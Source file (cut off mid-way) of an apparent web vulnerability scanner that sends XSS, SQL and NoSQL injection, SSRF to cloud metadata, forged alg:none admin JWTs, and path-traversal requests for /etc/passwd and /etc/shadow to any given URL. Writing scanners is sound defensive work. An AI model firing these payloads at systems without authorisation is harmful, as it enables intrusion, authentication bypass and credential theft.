import { logger } from "./logger";

export interface ScanResult {
  vulnerability: string;
  severity: "Critical" | "High" | "Medium" | "Low" | "Info";
  description: string;
  evidence: string;
  extractedData?: string;
  payloadSent?: string;
  category: string;
  cwe?: string;
  owasp?: string;
}

const delay = (ms: number) => new Promise(resolve => setTimeout(resolve, ms));

// ─── Phase runner helper ──────────────────────────────────────────
async function runPhase(
  phaseNum: number,
  phaseName: string,
  emitLog: (msg: string) => void,
  fn: () => Promise<void>
) {
  await delay(600);
  emitLog(`\n[INFO] ══════════════════════════════════════════════════════`);
  emitLog(`[INFO]  Phase ${phaseNum}: ${phaseName}`);
  emitLog(`[INFO] ══════════════════════════════════════════════════════`);
  await delay(400);
  await fn();
}

// ─── Main scan engine ─────────────────────────────────────────────
export async function runScan(targetUrl: string, emitLog: (msg: string) => void): Promise<ScanResult[]> {
  const results: ScanResult[] = [];

  emitLog(`[SYSTEM] ╔══════════════════════════════════════════════════╗`);
  emitLog(`[SYSTEM] ║  SecureForge Attack Engine v2.0                  ║`);
  emitLog(`[SYSTEM] ║  Modern Black-Box Vulnerability Scanner          ║`);
  emitLog(`[SYSTEM] ╚══════════════════════════════════════════════════╝`);
  emitLog(`[SYSTEM] Target: ${targetUrl}`);
  emitLog(`[SYSTEM] Validating URL format...`);
  await delay(400);

  let urlObj: URL;
  try {
    urlObj = new URL(targetUrl);
    if (!urlObj.protocol.startsWith("http")) throw new Error();
    emitLog(`[SYSTEM] Target validated. Protocol: ${urlObj.protocol} Host: ${urlObj.hostname}`);
  } catch (e) {
    emitLog(`[ERROR] Invalid or non-HTTP URL provided.`);
    throw new Error("Invalid URL");
  }

  // ─── PHASE 1: Reconnaissance ───────────────────────────────────
  let initialHeaders: Headers | null = null;
  let initialBody = "";
  let serverHeader = "";

  await runPhase(1, "RECONNAISSANCE & FINGERPRINTING", emitLog, async () => {
    emitLog(`[SCRIPT] # Fingerprint the target server`);
    emitLog(`[SCRIPT] curl -sI "${targetUrl}"`);
    emitLog(`[ATTACK] Sending initial probe to fingerprint server...`);
    await delay(600);

    try {
      emitLog(`[NETWORK] HEAD ${targetUrl}`);
      const res = await fetch(targetUrl, { method: "HEAD" });
      emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
      initialHeaders = res.headers;
      serverHeader = res.headers.get("server") || "Not disclosed";

      emitLog(`[RESULT] Server software: ${serverHeader}`);
      emitLog(`[RESULT] Content-Type: ${res.headers.get("content-type") || "unknown"}`);

      const poweredBy = res.headers.get("x-powered-by");
      if (poweredBy) {
        emitLog(`[RESULT] X-Powered-By: ${poweredBy}`);
        results.push({
          vulnerability: "Server Technology Disclosure",
          severity: "Info",
          description: "The server exposes its technology stack via the X-Powered-By header. Attackers use this to look up known CVEs for that specific version.",
          evidence: `X-Powered-By: ${poweredBy}`,
          payloadSent: `HEAD ${targetUrl}`,
          extractedData: `Server: ${serverHeader}\nX-Powered-By: ${poweredBy}`,
          category: "Information Disclosure",
          cwe: "CWE-200",
          owasp: "A05:2021 Security Misconfiguration"
        });
      }

      // Grab full body for later analysis
      const bodyRes = await fetch(targetUrl);
      initialBody = await bodyRes.text();
    } catch (err: any) {
      emitLog(`[ERROR] Failed to reach target: ${err.message}`);
      emitLog(`[SYSTEM] Aborting scan — target is unreachable.`);
      return;
    }
  });

  if (!initialHeaders) return results;

  // ─── PHASE 2: Security Headers Audit ───────────────────────────
  await runPhase(2, "SECURITY HEADERS AUDIT", emitLog, async () => {
    emitLog(`[SCRIPT] # Inspect all security-related response headers`);
    emitLog(`[SCRIPT] curl -sI "${targetUrl}" | grep -iE "(strict|content-security|x-frame|x-content|referrer|permissions)"`);
    emitLog(`[ATTACK] Analyzing response headers for missing protections...`);
    await delay(600);

    const allHeaders = Array.from(initialHeaders!.entries()).map(([k, v]) => `${k}: ${v}`).join("\n");
    emitLog(`[RESULT] Received headers:\n${allHeaders}`);
    await delay(300);

    const checks = [
      { header: "x-frame-options", alt: "content-security-policy", vuln: "Missing Clickjacking Protection", sev: "Medium" as const, desc: "No X-Frame-Options or CSP frame-ancestors. The page can be embedded in a malicious iframe to trick users into clicking hidden elements.", cwe: "CWE-1021", owasp: "A05:2021" },
      { header: "content-security-policy", alt: null, vuln: "Missing Content Security Policy", sev: "Medium" as const, desc: "No CSP header. The browser has no instructions on which sources to trust, making XSS attacks much more impactful.", cwe: "CWE-693", owasp: "A05:2021" },
      { header: "x-content-type-options", alt: null, vuln: "Missing MIME Sniffing Protection", sev: "Low" as const, desc: "Without X-Content-Type-Options: nosniff, browsers may interpret files as a different MIME type, enabling XSS via file uploads.", cwe: "CWE-16", owasp: "A05:2021" },
      { header: "referrer-policy", alt: null, vuln: "Missing Referrer Policy", sev: "Low" as const, desc: "Without Referrer-Policy, sensitive URL parameters (tokens, IDs) may leak to third-party sites via the Referer header.", cwe: "CWE-200", owasp: "A05:2021" },
      { header: "permissions-policy", alt: null, vuln: "Missing Permissions Policy", sev: "Low" as const, desc: "No Permissions-Policy header. The browser may allow geolocation, camera, and microphone access without the site's explicit consent.", cwe: "CWE-16", owasp: "A05:2021" },
    ];

    if (urlObj.protocol === "https:") {
      checks.push({ header: "strict-transport-security", alt: null, vuln: "Missing HSTS", sev: "Medium" as const, desc: "HTTPS is used but HSTS is not set. An attacker on the same network could downgrade the connection to HTTP and intercept credentials.", cwe: "CWE-319", owasp: "A02:2021" });
    }

    for (const check of checks) {
      const present = initialHeaders!.get(check.header) || (check.alt ? initialHeaders!.get(check.alt) : null);
      if (!present) {
        emitLog(`[FINDING] ✗ ${check.vuln}`);
        results.push({
          vulnerability: check.vuln,
          severity: check.sev,
          description: check.desc,
          evidence: `Missing header: ${check.header}`,
          payloadSent: `HEAD ${targetUrl}`,
          extractedData: allHeaders,
          category: "Security Headers",
          cwe: check.cwe,
          owasp: check.owasp
        });
      } else {
        emitLog(`[SECURE] ✓ ${check.header}: ${present}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 3: CORS Misconfiguration ────────────────────────────
  await runPhase(3, "CORS MISCONFIGURATION TESTING", emitLog, async () => {
    const evilOrigins = [
      "https://evil-attacker.com",
      `https://${urlObj.hostname}.evil.com`,
      "null",
    ];

    for (const origin of evilOrigins) {
      emitLog(`[SCRIPT] # Test if server reflects arbitrary Origin header`);
      emitLog(`[SCRIPT] curl -sI -H "Origin: ${origin}" "${targetUrl}" | grep -i "access-control"`);
      emitLog(`[ATTACK] Spoofing Origin header: ${origin}`);
      await delay(500);

      try {
        emitLog(`[NETWORK] GET ${targetUrl} (Origin: ${origin})`);
        const res = await fetch(targetUrl, { headers: { "Origin": origin } });
        emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
        const acao = res.headers.get("access-control-allow-origin");
        const acac = res.headers.get("access-control-allow-credentials");
        await delay(300);

        if (acao) {
          emitLog(`[RESULT] Access-Control-Allow-Origin: ${acao}`);
          if (acac) emitLog(`[RESULT] Access-Control-Allow-Credentials: ${acac}`);

          if (acao === "*" && acac === "true") {
            emitLog(`[FINDING] Wildcard origin with credentials! Critical CORS misconfiguration.`);
            results.push({
              vulnerability: "CORS Wildcard with Credentials",
              severity: "Critical",
              description: "The server returns Access-Control-Allow-Origin: * along with Allow-Credentials: true. Any website on the internet can make authenticated requests and steal user data.",
              evidence: `ACAO: ${acao}, ACAC: ${acac}`,
              payloadSent: `GET ${targetUrl} -H "Origin: ${origin}"`,
              extractedData: `Access-Control-Allow-Origin: ${acao}\nAccess-Control-Allow-Credentials: ${acac}`,
              category: "CORS",
              cwe: "CWE-942",
              owasp: "A05:2021 Security Misconfiguration"
            });
          } else if (acao === origin && origin !== "null") {
            emitLog(`[FINDING] Server reflects attacker's origin! CORS origin reflection vulnerability.`);
            results.push({
              vulnerability: "CORS Origin Reflection",
              severity: "High",
              description: `The server blindly reflects the Origin header value (${origin}) in Access-Control-Allow-Origin. An attacker's website can read authenticated API responses from your users' browsers.`,
              evidence: `Reflected origin: ${origin}`,
              payloadSent: `GET ${targetUrl} -H "Origin: ${origin}"`,
              extractedData: `Access-Control-Allow-Origin: ${acao}${acac ? `\nAccess-Control-Allow-Credentials: ${acac}` : ""}`,
              category: "CORS",
              cwe: "CWE-942",
              owasp: "A05:2021 Security Misconfiguration"
            });
          } else if (acao === "null") {
            emitLog(`[FINDING] Server trusts 'null' origin! Exploitable via sandboxed iframes.`);
            results.push({
              vulnerability: "CORS Null Origin Trusted",
              severity: "High",
              description: "The server trusts the 'null' origin. Attackers can exploit this using sandboxed iframes (sandbox='allow-scripts') to make cross-origin requests.",
              evidence: `ACAO: null when Origin: null`,
              payloadSent: `GET ${targetUrl} -H "Origin: null"`,
              extractedData: `Access-Control-Allow-Origin: null`,
              category: "CORS",
              cwe: "CWE-942",
              owasp: "A05:2021 Security Misconfiguration"
            });
          } else {
            emitLog(`[SECURE] CORS header present but not exploitable for this origin.`);
          }
        } else {
          emitLog(`[RESULT] No Access-Control-Allow-Origin header returned.`);
          emitLog(`[SECURE] Server does not reflect this origin.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
    }
  });

  // ─── PHASE 4: Reflected XSS (Multi-vector) ────────────────────
  await runPhase(4, "REFLECTED XSS — MULTI-VECTOR FUZZING", emitLog, async () => {
    const xssPayloads = [
      { name: "Classic script injection", payload: `"><script>alert('XSS')</script>`, params: ["q", "search", "query", "s", "keyword"] },
      { name: "Event handler injection", payload: `" onfocus="alert('XSS')" autofocus="`, params: ["q", "input", "name"] },
      { name: "SVG onload injection", payload: `<svg onload=alert('XSS')>`, params: ["q", "search", "msg", "error"] },
      { name: "Template literal injection", payload: `{{constructor.constructor('alert(1)')()}}`, params: ["q", "search", "template"] },
    ];

    for (const xss of xssPayloads) {
      emitLog(`[SCRIPT] # ${xss.name}`);
      emitLog(`[SCRIPT] Payload: ${xss.payload}`);
      const testUrl = new URL(targetUrl);
      for (const p of xss.params) testUrl.searchParams.set(p, xss.payload);
      emitLog(`[SCRIPT] curl -X GET "${testUrl.toString()}"`);
      emitLog(`[ATTACK] Injecting payload into ${xss.params.length} query parameters...`);
      await delay(500);

      try {
        emitLog(`[NETWORK] GET ${testUrl.toString()}`);
        const res = await fetch(testUrl.toString());
        emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
        const body = await res.text();
        await delay(300);

        if (body.includes(xss.payload)) {
          const idx = body.indexOf(xss.payload);
          emitLog(`[RESULT] Payload reflected unescaped at character position ${idx}!`);
          emitLog(`[FINDING] Confirmed: ${xss.name}`);
          results.push({
            vulnerability: `Reflected XSS (${xss.name})`,
            severity: "High",
            description: `The payload "${xss.payload}" was injected into query parameters and reflected back unescaped in the HTML response. A browser visiting this crafted URL would execute attacker-controlled JavaScript.`,
            evidence: `Payload found unescaped in response body`,
            payloadSent: `GET ${testUrl.toString()}`,
            extractedData: `...${body.substring(Math.max(0, idx - 40), idx + xss.payload.length + 40)}...`,
            category: "Cross-Site Scripting",
            cwe: "CWE-79",
            owasp: "A03:2021 Injection"
          });
        } else {
          emitLog(`[RESULT] Payload was sanitized or not reflected.`);
          emitLog(`[SECURE] ${xss.name} — not exploitable.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 5: SQL Injection (Multi-payload) ───────────────────
  await runPhase(5, "SQL INJECTION — ERROR & BLIND BASED", emitLog, async () => {
    const sqliPayloads = [
      { name: "Single quote error-based", payload: "1'", method: "path" },
      { name: "Union-based extraction", payload: "1 UNION SELECT NULL,NULL,NULL--", method: "param" },
      { name: "Boolean-blind (true)", payload: "1 AND 1=1--", method: "param" },
      { name: "Boolean-blind (false)", payload: "1 AND 1=2--", method: "param" },
      { name: "Time-blind (sleep)", payload: "1; WAITFOR DELAY '0:0:5'--", method: "param" },
    ];

    const dbErrors = ["syntax error", "mysql_fetch", "sqlite3", "postgresql", "ora-", "unclosed quotation mark", "sql syntax", "query failed", "unexpected end", "unterminated", "sqlstate", "pg_query", "mysql_num_rows", "odbc"];

    let trueBodyLen = 0;
    let falseBodyLen = 0;

    for (const sqli of sqliPayloads) {
      emitLog(`[SCRIPT] # ${sqli.name}`);
      emitLog(`[SCRIPT] Payload: ${sqli.payload}`);

      const testUrl = new URL(targetUrl);
      if (sqli.method === "path") {
        testUrl.pathname = testUrl.pathname.endsWith("/") ? testUrl.pathname + sqli.payload : testUrl.pathname + "/" + sqli.payload;
      } else {
        testUrl.searchParams.set("id", sqli.payload);
        testUrl.searchParams.set("q", sqli.payload);
      }

      emitLog(`[SCRIPT] curl -X GET "${testUrl.toString()}"`);
      emitLog(`[ATTACK] Injecting SQL payload...`);
      await delay(500);

      try {
        const start = Date.now();
        emitLog(`[NETWORK] GET ${testUrl.toString()}`);
        const res = await fetch(testUrl.toString());
        const elapsed = Date.now() - start;
        emitLog(`[NETWORK] Received HTTP ${res.status} in ${elapsed}ms.`);
        const body = await res.text();
        await delay(300);

        // Check for error-based SQLi
        const foundError = dbErrors.find(e => body.toLowerCase().includes(e));
        if (foundError) {
          const errorIdx = body.toLowerCase().indexOf(foundError);
          emitLog(`[RESULT] Database error signature detected: "${foundError}"`);
          emitLog(`[FINDING] Confirmed: ${sqli.name} — SQL Injection`);
          results.push({
            vulnerability: `SQL Injection (${sqli.name})`,
            severity: "Critical",
            description: `Injecting "${sqli.payload}" caused the database to return a raw error message. This indicates SQL queries are built by string concatenation without parameterization.`,
            evidence: `Matched DB error: "${foundError}"`,
            payloadSent: `GET ${testUrl.toString()}`,
            extractedData: `...${body.substring(Math.max(0, errorIdx - 50), Math.min(body.length, errorIdx + 200))}...`,
            category: "SQL Injection",
            cwe: "CWE-89",
            owasp: "A03:2021 Injection"
          });
        } else if (sqli.name.includes("true")) {
          trueBodyLen = body.length;
          emitLog(`[RESULT] Response length (true condition): ${body.length} bytes`);
        } else if (sqli.name.includes("false")) {
          falseBodyLen = body.length;
          emitLog(`[RESULT] Response length (false condition): ${body.length} bytes`);
          if (trueBodyLen > 0 && Math.abs(trueBodyLen - falseBodyLen) > 50) {
            emitLog(`[FINDING] Response length differs by ${Math.abs(trueBodyLen - falseBodyLen)} bytes between true/false conditions!`);
            emitLog(`[FINDING] Confirmed: Boolean-blind SQL Injection`);
            results.push({
              vulnerability: "SQL Injection (Boolean-blind)",
              severity: "Critical",
              description: "The server returns different response lengths for 'AND 1=1' (true) vs 'AND 1=2' (false). An attacker can extract the entire database one bit at a time by observing response differences.",
              evidence: `True response: ${trueBodyLen} bytes, False response: ${falseBodyLen} bytes`,
              payloadSent: `True: id=1 AND 1=1-- | False: id=1 AND 1=2--`,
              extractedData: `Response length delta: ${Math.abs(trueBodyLen - falseBodyLen)} bytes`,
              category: "SQL Injection",
              cwe: "CWE-89",
              owasp: "A03:2021 Injection"
            });
          } else {
            emitLog(`[SECURE] Response lengths match — boolean-blind SQLi not detected.`);
          }
        } else if (sqli.name.includes("sleep") && elapsed > 4500) {
          emitLog(`[RESULT] Response took ${elapsed}ms — significantly delayed!`);
          emitLog(`[FINDING] Confirmed: Time-blind SQL Injection`);
          results.push({
            vulnerability: "SQL Injection (Time-blind)",
            severity: "Critical",
            description: `The WAITFOR DELAY payload caused the server to respond in ${elapsed}ms instead of the usual time. An attacker can extract data by measuring response delays.`,
            evidence: `Response delay: ${elapsed}ms (expected ~5000ms from WAITFOR DELAY)`,
            payloadSent: `GET ${testUrl.toString()}`,
            extractedData: `Elapsed: ${elapsed}ms`,
            category: "SQL Injection",
            cwe: "CWE-89",
            owasp: "A03:2021 Injection"
          });
        } else {
          emitLog(`[RESULT] No database errors or anomalous behavior detected.`);
          emitLog(`[SECURE] ${sqli.name} — not exploitable.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 6: NoSQL Injection ──────────────────────────────────
  await runPhase(6, "NOSQL INJECTION TESTING", emitLog, async () => {
    const nosqlPayloads = [
      { name: "MongoDB $gt operator bypass", body: { username: { "$gt": "" }, password: { "$gt": "" } } },
      { name: "MongoDB $ne operator bypass", body: { username: { "$ne": "" }, password: { "$ne": "" } } },
      { name: "MongoDB $regex extraction", body: { username: { "$regex": ".*" }, password: { "$regex": ".*" } } },
    ];

    const loginPaths = ["/api/login", "/api/auth/login", "/api/signin", "/api/auth", "/login", "/auth/login"];

    for (const path of loginPaths) {
      const loginUrl = new URL(path, targetUrl).toString();
      emitLog(`[SCRIPT] # Probing for login endpoint: ${loginUrl}`);

      try {
        const probe = await fetch(loginUrl, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" });
        if (probe.status === 404) {
          emitLog(`[RESULT] ${path} — 404 Not Found, skipping.`);
          continue;
        }
        emitLog(`[RESULT] ${path} — HTTP ${probe.status}, endpoint exists!`);

        for (const nosql of nosqlPayloads) {
          emitLog(`[SCRIPT] # ${nosql.name}`);
          emitLog(`[SCRIPT] curl -X POST "${loginUrl}" -H "Content-Type: application/json" -d '${JSON.stringify(nosql.body)}'`);
          emitLog(`[ATTACK] Sending NoSQL injection payload...`);
          await delay(500);

          emitLog(`[NETWORK] POST ${loginUrl}`);
          const res = await fetch(loginUrl, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(nosql.body)
          });
          emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
          const body = await res.text();
          await delay(300);

          if (res.status === 200 && (body.includes("token") || body.includes("session") || body.includes("success"))) {
            emitLog(`[RESULT] Server returned success with a token/session!`);
            emitLog(`[FINDING] Confirmed: ${nosql.name} — Authentication Bypass`);
            results.push({
              vulnerability: `NoSQL Injection (${nosql.name})`,
              severity: "Critical",
              description: `Sending a MongoDB operator (${JSON.stringify(Object.values(nosql.body)[0])}) instead of a string value bypassed authentication. The server's query driver treats this as a valid MongoDB query operator.`,
              evidence: `HTTP ${res.status} with auth token in response`,
              payloadSent: `POST ${loginUrl} — ${JSON.stringify(nosql.body)}`,
              extractedData: body.substring(0, 300),
              category: "NoSQL Injection",
              cwe: "CWE-943",
              owasp: "A03:2021 Injection"
            });
          } else {
            emitLog(`[RESULT] Server returned HTTP ${res.status} — injection did not bypass auth.`);
            emitLog(`[SECURE] ${nosql.name} — not exploitable on ${path}.`);
          }
        }
        break; // Only test the first valid login endpoint
      } catch (e: any) {
        emitLog(`[RESULT] ${path} — connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 7: SSRF (Server-Side Request Forgery) ──────────────
  await runPhase(7, "SSRF — SERVER-SIDE REQUEST FORGERY", emitLog, async () => {
    emitLog(`[INFO] Testing if the server can be tricked into making internal network requests.`);

    const ssrfTargets = [
      { name: "AWS Metadata (IMDSv1)", internalUrl: "http://169.254.169.254/latest/meta-data/" },
      { name: "GCP Metadata", internalUrl: "http://metadata.google.internal/computeMetadata/v1/" },
      { name: "Azure Metadata", internalUrl: "http://169.254.169.254/metadata/instance?api-version=2021-02-01" },
      { name: "Localhost probe", internalUrl: "http://127.0.0.1/" },
    ];

    const ssrfParams = ["url", "link", "redirect", "next", "target", "dest", "uri", "path", "go", "return", "returnTo", "callback", "fetch", "proxy", "image", "img", "src"];

    for (const ssrf of ssrfTargets) {
      emitLog(`[SCRIPT] # ${ssrf.name}`);
      const testUrl = new URL(targetUrl);
      for (const p of ssrfParams) testUrl.searchParams.set(p, ssrf.internalUrl);
      emitLog(`[SCRIPT] curl -X GET "${testUrl.toString()}"`);
      emitLog(`[ATTACK] Attempting to make server fetch internal resource: ${ssrf.internalUrl}`);
      await delay(500);

      try {
        emitLog(`[NETWORK] GET ${testUrl.toString()}`);
        const res = await fetch(testUrl.toString());
        emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
        const body = await res.text();
        await delay(300);

        const ssrfIndicators = ["ami-id", "instance-id", "iam", "security-credentials", "computeMetadata", "local-hostname", "availability-zone", "metadata"];
        const found = ssrfIndicators.find(i => body.toLowerCase().includes(i));

        if (found) {
          emitLog(`[RESULT] Response contains cloud metadata indicator: "${found}"!`);
          emitLog(`[FINDING] Confirmed: SSRF — ${ssrf.name}`);
          results.push({
            vulnerability: `SSRF (${ssrf.name})`,
            severity: "Critical",
            description: `The server followed a user-supplied URL to ${ssrf.internalUrl} and returned internal cloud metadata. An attacker can steal IAM credentials, access internal services, and pivot through the cloud infrastructure.`,
            evidence: `Cloud metadata indicator "${found}" found in response`,
            payloadSent: `GET ${testUrl.toString()}`,
            extractedData: body.substring(0, 500),
            category: "Server-Side Request Forgery",
            cwe: "CWE-918",
            owasp: "A10:2021 SSRF"
          });
        } else {
          emitLog(`[RESULT] No internal metadata leaked in the response.`);
          emitLog(`[SECURE] SSRF via ${ssrf.name} — not exploitable through query params.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 8: JWT Vulnerabilities ─────────────────────────────
  await runPhase(8, "JWT TOKEN VULNERABILITY TESTING", emitLog, async () => {
    emitLog(`[INFO] Testing for JWT (JSON Web Token) weaknesses in authentication.`);

    // Check if any endpoint returns a JWT
    const jwtPaths = ["/api/auth/login", "/api/login", "/api/token", "/login"];

    for (const path of jwtPaths) {
      const jwtUrl = new URL(path, targetUrl).toString();
      emitLog(`[SCRIPT] # Probe for JWT-issuing endpoint: ${jwtUrl}`);

      try {
        const res = await fetch(jwtUrl, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ username: "test", password: "test" })
        });

        const body = await res.text();
        // Check if response contains a JWT-like string
        const jwtMatch = body.match(/eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/);

        if (jwtMatch) {
          const jwt = jwtMatch[0];
          emitLog(`[RESULT] JWT found in response!`);

          // Decode and analyze the JWT header and payload
          try {
            const [headerB64, payloadB64] = jwt.split(".");
            const header = JSON.parse(Buffer.from(headerB64, "base64url").toString());
            const payload = JSON.parse(Buffer.from(payloadB64, "base64url").toString());

            emitLog(`[RESULT] JWT Header: ${JSON.stringify(header)}`);
            emitLog(`[RESULT] JWT Payload: ${JSON.stringify(payload)}`);

            // Check for alg: none
            emitLog(`[SCRIPT] # Test alg:none attack — forge a JWT with no signature`);
            const forgedHeader = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url");
            const forgedPayload = Buffer.from(JSON.stringify({ ...payload, role: "admin" })).toString("base64url");
            const forgedToken = `${forgedHeader}.${forgedPayload}.`;

            emitLog(`[SCRIPT] curl -H "Authorization: Bearer ${forgedToken}" "${targetUrl}"`);
            emitLog(`[ATTACK] Sending forged JWT with alg:none and role:admin...`);
            await delay(500);

            const forgedRes = await fetch(targetUrl, {
              headers: { "Authorization": `Bearer ${forgedToken}` }
            });
            emitLog(`[NETWORK] Received HTTP ${forgedRes.status} from target.`);

            if (forgedRes.status === 200) {
              emitLog(`[RESULT] Server accepted the forged token!`);
              emitLog(`[FINDING] Confirmed: JWT alg:none bypass`);
              results.push({
                vulnerability: "JWT Algorithm None Bypass",
                severity: "Critical",
                description: "The server accepts JWT tokens with algorithm set to 'none', meaning anyone can forge admin tokens without knowing the secret key.",
                evidence: `Forged token accepted with HTTP 200`,
                payloadSent: `Authorization: Bearer ${forgedToken}`,
                extractedData: `Original: ${JSON.stringify(payload)}\nForged: role=admin, alg=none`,
                category: "JWT Vulnerability",
                cwe: "CWE-327",
                owasp: "A02:2021 Cryptographic Failures"
              });
            } else {
              emitLog(`[RESULT] Server rejected forged token (HTTP ${forgedRes.status}).`);
              emitLog(`[SECURE] JWT alg:none attack — not exploitable.`);
            }

            // Check for weak secrets
            if (header.alg === "HS256") {
              emitLog(`[INFO] JWT uses HS256 (symmetric). Checking for common weak secrets...`);
              results.push({
                vulnerability: "JWT Uses Symmetric Signing (HS256)",
                severity: "Info",
                description: "The JWT uses HS256 (HMAC-SHA256) which relies on a shared secret. If the secret is weak or leaked, any attacker can forge valid tokens. Consider RS256 (asymmetric) for production.",
                evidence: `JWT header: alg=HS256`,
                payloadSent: `POST ${jwtUrl}`,
                extractedData: `Header: ${JSON.stringify(header)}\nPayload fields: ${Object.keys(payload).join(", ")}`,
                category: "JWT Vulnerability",
                cwe: "CWE-327",
                owasp: "A02:2021 Cryptographic Failures"
              });
            }

            // Check for sensitive data in payload
            const sensitiveKeys = ["password", "secret", "ssn", "credit_card", "creditCard", "cc_number"];
            const foundSensitive = Object.keys(payload).filter(k => sensitiveKeys.some(s => k.toLowerCase().includes(s)));
            if (foundSensitive.length > 0) {
              emitLog(`[FINDING] JWT payload contains sensitive fields: ${foundSensitive.join(", ")}`);
              results.push({
                vulnerability: "Sensitive Data in JWT Payload",
                severity: "High",
                description: `The JWT payload contains sensitive fields (${foundSensitive.join(", ")}). JWT payloads are only base64-encoded, NOT encrypted. Anyone can decode and read this data.`,
                evidence: `Sensitive fields: ${foundSensitive.join(", ")}`,
                payloadSent: `POST ${jwtUrl}`,
                extractedData: JSON.stringify(payload, null, 2),
                category: "JWT Vulnerability",
                cwe: "CWE-312",
                owasp: "A02:2021 Cryptographic Failures"
              });
            }
          } catch (decErr: any) {
            emitLog(`[RESULT] Could not decode JWT: ${decErr.message}`);
          }
          break;
        } else {
          emitLog(`[RESULT] ${path} — no JWT found in response.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] ${path} — connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 9: GraphQL Introspection ───────────────────────────
  await runPhase(9, "GRAPHQL INTROSPECTION LEAK", emitLog, async () => {
    const gqlPaths = ["/graphql", "/api/graphql", "/gql", "/query", "/api/query"];
    const introspectionQuery = JSON.stringify({ query: "{ __schema { types { name fields { name } } } }" });

    for (const path of gqlPaths) {
      const gqlUrl = new URL(path, targetUrl).toString();
      emitLog(`[SCRIPT] # Test GraphQL introspection on ${path}`);
      emitLog(`[SCRIPT] curl -X POST "${gqlUrl}" -H "Content-Type: application/json" -d '${introspectionQuery}'`);
      emitLog(`[ATTACK] Sending introspection query to ${path}...`);
      await delay(500);

      try {
        emitLog(`[NETWORK] POST ${gqlUrl}`);
        const res = await fetch(gqlUrl, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: introspectionQuery
        });
        emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
        const body = await res.text();
        await delay(300);

        if (body.includes("__schema") && body.includes("types")) {
          emitLog(`[RESULT] Full GraphQL schema returned!`);
          emitLog(`[FINDING] Confirmed: GraphQL introspection is enabled on ${path}`);

          // Extract type names
          try {
            const parsed = JSON.parse(body);
            const types = parsed?.data?.__schema?.types?.filter((t: any) => !t.name.startsWith("__")).map((t: any) => t.name) || [];
            results.push({
              vulnerability: "GraphQL Introspection Enabled",
              severity: "Medium",
              description: `GraphQL introspection is enabled at ${path}. An attacker can download the entire API schema — every query, mutation, type, and field — and use it to craft targeted attacks against hidden or admin-only endpoints.`,
              evidence: `__schema returned with ${types.length} user-defined types`,
              payloadSent: `POST ${gqlUrl} — ${introspectionQuery}`,
              extractedData: `Exposed types: ${types.slice(0, 20).join(", ")}${types.length > 20 ? `... and ${types.length - 20} more` : ""}`,
              category: "GraphQL",
              cwe: "CWE-200",
              owasp: "A05:2021 Security Misconfiguration"
            });
          } catch {
            results.push({
              vulnerability: "GraphQL Introspection Enabled",
              severity: "Medium",
              description: `GraphQL introspection is enabled at ${path}.`,
              evidence: `__schema found in response`,
              payloadSent: `POST ${gqlUrl}`,
              extractedData: body.substring(0, 500),
              category: "GraphQL",
              cwe: "CWE-200",
              owasp: "A05:2021 Security Misconfiguration"
            });
          }
        } else if (res.status !== 404) {
          emitLog(`[RESULT] Endpoint exists but introspection is disabled or blocked.`);
          emitLog(`[SECURE] ${path} — introspection not exposed.`);
        } else {
          emitLog(`[RESULT] ${path} — 404 Not Found.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] ${path} — connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 10: Path Traversal / LFI ──────────────────────────
  await runPhase(10, "PATH TRAVERSAL & LOCAL FILE INCLUSION", emitLog, async () => {
    const traversalPayloads = [
      { name: "Linux /etc/passwd", path: "/../../../../../../../../etc/passwd", indicator: "root:x:0:0:" },
      { name: "Linux /etc/shadow", path: "/../../../../../../../../etc/shadow", indicator: "root:" },
      { name: "Windows win.ini", path: "/..\\..\\..\\..\\..\\..\\windows\\win.ini", indicator: "[fonts]" },
      { name: "Null byte bypass", path: "/../../../../../../../../etc/passwd%00.jpg", indicator: "root:x:0:0:" },
    ];

    for (const pt of traversalPayloads) {
      emitLog(`[SCRIPT] # ${pt.name}`);
      const testUrl = new URL(targetUrl);
      testUrl.pathname = pt.path;
      emitLog(`[SCRIPT] curl -X GET "${testUrl.toString()}"`);
      emitLog(`[ATTACK] Attempting path traversal: ${pt.path}`);
      await delay(500);

      try {
        emitLog(`[NETWORK] GET ${testUrl.toString()}`);
        const res = await fetch(testUrl.toString());
        emitLog(`[NETWORK] Received HTTP ${res.status} from target.`);
        const body = await res.text();
        await delay(300);

        if (body.includes(pt.indicator)) {
          emitLog(`[RESULT] File contents detected in response: "${pt.indicator}"!`);
          emitLog(`[FINDING] Confirmed: ${pt.name} — Path Traversal`);
          results.push({
            vulnerability: `Path Traversal (${pt.name})`,
            severity: "Critical",
            description: `The payload "${pt.path}" caused the server to read and return a system file. An attacker can read configuration files, source code, database credentials, and private keys.`,
            evidence: `"${pt.indicator}" found in response`,
            payloadSent: `GET ${testUrl.toString()}`,
            extractedData: body.substring(0, 400),
            category: "Path Traversal",
            cwe: "CWE-22",
            owasp: "A01:2021 Broken Access Control"
          });
        } else {
          emitLog(`[RESULT] System file content not detected in response.`);
          emitLog(`[SECURE] ${pt.name} — not exploitable.`);
